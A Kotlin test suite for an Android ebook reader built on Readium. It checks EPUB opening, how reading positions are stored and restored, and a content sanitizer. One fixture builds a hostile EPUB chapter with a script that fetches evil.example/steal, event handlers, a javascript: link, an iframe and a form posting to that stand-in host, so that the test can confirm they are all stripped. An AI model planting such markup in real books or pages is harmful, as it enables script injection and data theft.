@file:OptIn(org.readium.r2.shared.ExperimentalReadiumApi::class)

package app.moreader.feature.reader.readium

import android.content.Context
import androidx.test.core.app.ApplicationProvider
import app.moreader.feature.reader.BookFormat
import app.moreader.feature.reader.TestFiles
import app.moreader.feature.reader.locator.BookPosition
import kotlinx.coroutines.runBlocking
import kotlinx.serialization.json.Json
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import org.junit.runner.RunWith
import org.readium.r2.shared.publication.Locator
import org.readium.r2.shared.util.Try
import org.readium.r2.shared.util.Url
import org.readium.r2.shared.util.getOrElse
import org.robolectric.RobolectricTestRunner
import java.io.File
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

@RunWith(RobolectricTestRunner::class)
class ReadiumBookTest {
    @get:Rule val folder = TemporaryFolder()
    private val context: Context = ApplicationProvider.getApplicationContext()
    private val epub: File get() = TestFiles.resource("fixtures/mini.epub")

    private fun open(
        file: File = epub,
        format: BookFormat = BookFormat.Epub,
    ): ReadiumBook =
        runBlocking { ReadiumBook.open(context, file, format) }.getOrElse { error("cannot open: ${it.message}") }

    @Test fun `opens an epub from a local file`() {
        val book = open()
        assertEquals("Mini Book", book.title)
        assertEquals(listOf("Chapter 1", "Chapter 2", "Chapter 3"), book.toc.map { it.label })
        assertTrue("positions: ${book.positionCount}", book.positionCount >= 3)
        assertEquals(3, book.publication.readingOrder.size)
        book.toc.forEach { assertNotNull(book.linkOf(it)) }
        book.close()
    }

    @Test fun `a file that is not a book is refused with a reason`() {
        val junk = folder.newFile("junk.epub").apply { writeText("this is not a zip") }
        val result = runBlocking { ReadiumBook.open(context, junk, BookFormat.Epub) }
        assertTrue(result is Try.Failure)
        val error = (result as Try.Failure).value
        assertTrue(error.message, error is BookOpenError.NotSupported || error is BookOpenError.Unreadable)
        assertTrue(error.message.isNotBlank())
    }

    @Test fun `a locator the web wrote restores to the same chapter and progression`() {
        val book = open()
        runBlocking {
            for ((name, href, progression, total) in listOf(
                Quad("web-epub-cfi", "OEBPS/ch2.xhtml", 0.25, 0.4),
                Quad("web-epub-space-in-name", "OEBPS/text/chapter 3.xhtml", 0.6, 0.8),
            )) {
                val locator = TestFiles.locator(name).toReadiumLocator(book.publication, BookFormat.Epub)
                assertNotNull(name, locator)
                assertEquals(name, href, locator!!.href.path)
                assertEquals(name, progression, locator.locations.progression!!, 0.0)
                assertEquals(name, total, locator.locations.totalProgression!!, 0.0)
            }
            // The percent-encoded form is what Readium itself uses for the same file.
            val third = TestFiles.locator("web-epub-space-in-name").toReadiumLocator(book.publication, BookFormat.Epub)!!
            assertEquals("OEBPS/text/chapter%203.xhtml", third.href.toString())
            assertEquals(third.href, book.publication.readingOrder[2].url())
        }
    }

    @Test fun `a chapter without progression opens at its start, one from another file falls back to the whole-book position`() {
        val book = open()
        runBlocking {
            val atStart = TestFiles.locator("web-epub-no-progression").toReadiumLocator(book.publication, BookFormat.Epub)!!
            assertEquals("OEBPS/ch1.xhtml", atStart.href.path)
            assertEquals(0.05, atStart.locations.totalProgression!!, 0.0)

            val elsewhere = BookPosition("OEBPS/gone.xhtml", progression = 0.2, totalProgression = 0.9)
            val located = elsewhere.toReadiumLocator(book.publication, BookFormat.Epub)!!
            assertEquals("OEBPS/text/chapter 3.xhtml", located.href.path) // 90% of the book is in the last chapter
            assertNull(BookPosition("OEBPS/gone.xhtml").toReadiumLocator(book.publication, BookFormat.Epub))
            // an href spelled the old way still finds its chapter
            assertEquals(
                "OEBPS/ch2.xhtml",
                BookPosition("/OEBPS/ch2.xhtml").toReadiumLocator(book.publication, BookFormat.Epub)!!.href.path,
            )
        }
    }

    @Test fun `what readium reports is saved the way the web reads it`() {
        val book = open()
        runBlocking {
            val locator =
                Locator(
                    href = Url("OEBPS/text/chapter%203.xhtml")!!,
                    mediaType = org.readium.r2.shared.util.mediatype.MediaType.XHTML,
                    title = "Chapter 3",
                    locations = Locator.Locations(progression = 0.6, totalProgression = 0.8, position = 9),
                )
            val saved = locator.toBookPosition(BookFormat.Epub, book.positionCount)
            // exactly the file the web client's parseLocator/restoreTarget was run on (see the README there)
            assertEquals(TestFiles.locator("android-epub"), saved)
            assertEquals(Json.parseToJsonElement(TestFiles.text("locators/android-epub.json")), saved.toJson())
            assertEquals(80.0, saved.percent, 0.0)
            // and round trip: this app reads its own locator back to the same place
            val back = saved.toReadiumLocator(book.publication, BookFormat.Epub)!!
            assertEquals(locator.href, back.href)
            assertEquals(0.6, back.locations.progression!!, 0.0)
        }
    }

    @Test fun `a pdf page is saved as the web saves it, from the position`() {
        val saved = Locator(
            href = Url("book.pdf")!!,
            mediaType = org.readium.r2.shared.util.mediatype.MediaType.PDF,
            locations = Locator.Locations(position = 5),
        ).toBookPosition(BookFormat.Pdf, pages = 10)
        assertEquals(TestFiles.locator("android-pdf"), saved)
        assertEquals(50.0, saved.percent, 0.0)
        // the web's own pdfLocator(5, 10) is the same JSON (only the order of the keys differs)
        assertEquals(Json.parseToJsonElement(TestFiles.text("locators/web-pdf.json")), saved.toJson())
    }

    @Test fun `scripts and handlers in a book never reach the web view, and every page carries the policy`() {
        val hostile = hostileEpub()
        val book = open(hostile)
        runBlocking {
            val bytes = book.publication
                .get(Url("OEBPS/ch1.xhtml")!!)!!
                .read()
                .getOrElse { error("read failed") }
            val page = String(bytes, Charsets.UTF_8).lowercase()
            assertFalse(page, "<script" in page || "onclick" in page || "onerror" in page || "javascript:" in page)
            assertFalse(page, "<iframe" in page || "<object" in page || "<form" in page || "<base" in page)
            assertFalse(page, "evil.example/steal" in page)
            assertTrue(page, "the visible text" in page)
            assertTrue(page, "http-equiv=\"content-security-policy\"" in page)
            assertTrue(page, "script-src https://readium_assets" in page)
            // the policy comes first in the head, before anything the book put there
            assertTrue(page, page.substringAfter("<head>").trimStart().startsWith("<meta http-equiv=\"content-security-policy\""))
            // images and other non-markup files are served as they are
            assertEquals(
                "not really a png",
                String(
                    book.publication
                        .get(Url("OEBPS/pic.png")!!)!!
                        .read()
                        .getOrElse { error("png") },
                ),
            )
        }
    }

    @Test fun `readium's own http layer refuses everything`() {
        val result =
            runBlocking {
                NoNetworkHttpClient.stream(
                    org.readium.r2.shared.util.http
                        .HttpRequest(
                            org.readium.r2.shared.util
                                .AbsoluteUrl("https://example.org/x.png")!!,
                        ),
                )
            }
        assertTrue(result is Try.Failure)
    }

    private data class Quad(
        val name: String,
        val href: String,
        val progression: Double,
        val total: Double,
    )

    /** An EPUB whose one chapter tries everything the sanitizer exists for. */
    private fun hostileEpub(): File {
        val file = folder.newFile("hostile.epub")
        ZipOutputStream(file.outputStream()).use { zip ->
            fun add(
                name: String,
                text: String,
                stored: Boolean = false,
            ) {
                val entry = ZipEntry(name)
                if (stored) {
                    val bytes = text.toByteArray()
                    entry.method = ZipEntry.STORED
                    entry.size = bytes.size.toLong()
                    entry.compressedSize = bytes.size.toLong()
                    entry.crc = java.util.zip
                        .CRC32()
                        .also { it.update(bytes) }
                        .value
                }
                zip.putNextEntry(entry)
                zip.write(text.toByteArray())
                zip.closeEntry()
            }
            add("mimetype", "application/epub+zip", stored = true)
            add(
                "META-INF/container.xml",
                """<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>""",
            )
            add(
                "OEBPS/content.opf",
                """<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">x</dc:identifier><dc:title>Hostile</dc:title><dc:language>en</dc:language></metadata><manifest><item id="c1" href="ch1.xhtml" media-type="application/xhtml+xml"/><item id="p" href="pic.png" media-type="image/png"/></manifest><spine><itemref idref="c1"/></spine></package>""",
            )
            add(
                "OEBPS/ch1.xhtml",
                """<?xml version="1.0" encoding="UTF-8"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>x</title><script>fetch('https://evil.example/steal')</script><base href="https://evil.example/"/></head><body onload="x()"><p onclick="steal()">The visible text</p><a href="javascript:alert(1)">link</a><iframe src="https://evil.example/frame"></iframe><object data="x"></object><form action="https://evil.example/steal"><input name="q"/></form><img src="pic.png" onerror="steal()" alt="pic"/></body></html>""",
            )
            add("OEBPS/pic.png", "not really a png")
        }
        return file
    }
}
